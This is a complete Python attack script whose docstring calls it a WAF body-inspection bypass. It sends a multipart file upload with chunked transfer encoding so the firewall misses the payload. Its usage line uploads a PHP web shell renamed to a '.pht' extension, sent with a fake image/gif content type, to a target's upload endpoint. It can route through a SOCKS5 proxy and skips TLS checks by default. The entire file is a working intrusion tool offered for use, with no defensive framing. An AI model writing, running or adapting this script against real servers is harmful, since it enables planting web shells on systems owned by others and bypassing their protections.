#!/usr/bin/env python3
"""Chunked multipart uploader for WAF body-inspection bypass.

Usage:
  python3 chunked_multipart.py URL HOST FILENAME PAYLOAD_FILE [--field file] [--ctype image/gif]
  python3 chunked_multipart.py https://1.2.3.4/api/common/upload target.tld a.pht shell.php

Env:
  SOCKS5=127.0.0.1:9060   route through a SOCKS5 proxy (PySocks required)
  INSECURE=1              skip TLS verification (default on)
"""
import os, ssl, sys, time, socket


def build_body(field, filename, ctype, payload, boundary):
    head = (f'--{boundary}\r\n'
            f'Content-Disposition: form-data; name="{field}"; filename="{filename}"\r\n'
            f'Content-Type: {ctype}\r\n\r\n').encode()
    return head + payload + f'\r\n--{boundary}--\r\n'.encode()


def main():
    if len(sys.argv) < 5:
        print(__doc__); sys.exit(1)
    url, host, filename, payload_path = sys.argv[1:5]
    field = 'file'; ctype = 'image/gif'
    args = sys.argv[5:]
    for i, a in enumerate(args):
        if a == '--field' and i + 1 < len(args): field = args[i + 1]
        if a == '--ctype' and i + 1 < len(args): ctype = args[i + 1]
    payload = open(payload_path, 'rb').read()
    from urllib.parse import urlparse
    u = urlparse(url)
    secure = u.scheme == 'https'
    port = u.port or (443 if secure else 80)
    hostname = u.hostname
    path = u.path + (('?' + u.query) if u.query else '')
    boundary = '----Z%d' % int(time.time() * 1000)
    body = build_body(field, filename, ctype, payload, boundary)
    raw = (f'POST {path} HTTP/1.1\r\nHost: {host}\r\n'
           f'Content-Type: multipart/form-data; boundary={boundary}\r\n'
           f'Transfer-Encoding: chunked\r\nConnection: close\r\n\r\n').encode()
    chunk = ('%x\r\n' % len(body)).encode() + body + b'\r\n0\r\n\r\n'
    proxy = os.environ.get('SOCKS5')
    if proxy:
        import socks  # PySocks
        ph, pp = proxy.rsplit(':', 1)
        s = socks.socksocket(); s.set_proxy(socks.SOCKS5, ph, int(pp)); s.settimeout(30)
        s.connect((hostname, port))
    else:
        s = socket.create_connection((hostname, port), timeout=30)
    if secure:
        ctx = ssl.create_default_context()
        if os.environ.get('INSECURE', '1') == '1':
            ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
        s = ctx.wrap_socket(s, server_hostname=hostname)
    s.sendall(raw + chunk)
    out = b''
    while True:
        try: d = s.recv(65536)
        except Exception: break
        if not d: break
        out += d
    sys.stdout.buffer.write(out)


if __name__ == '__main__':
    main()
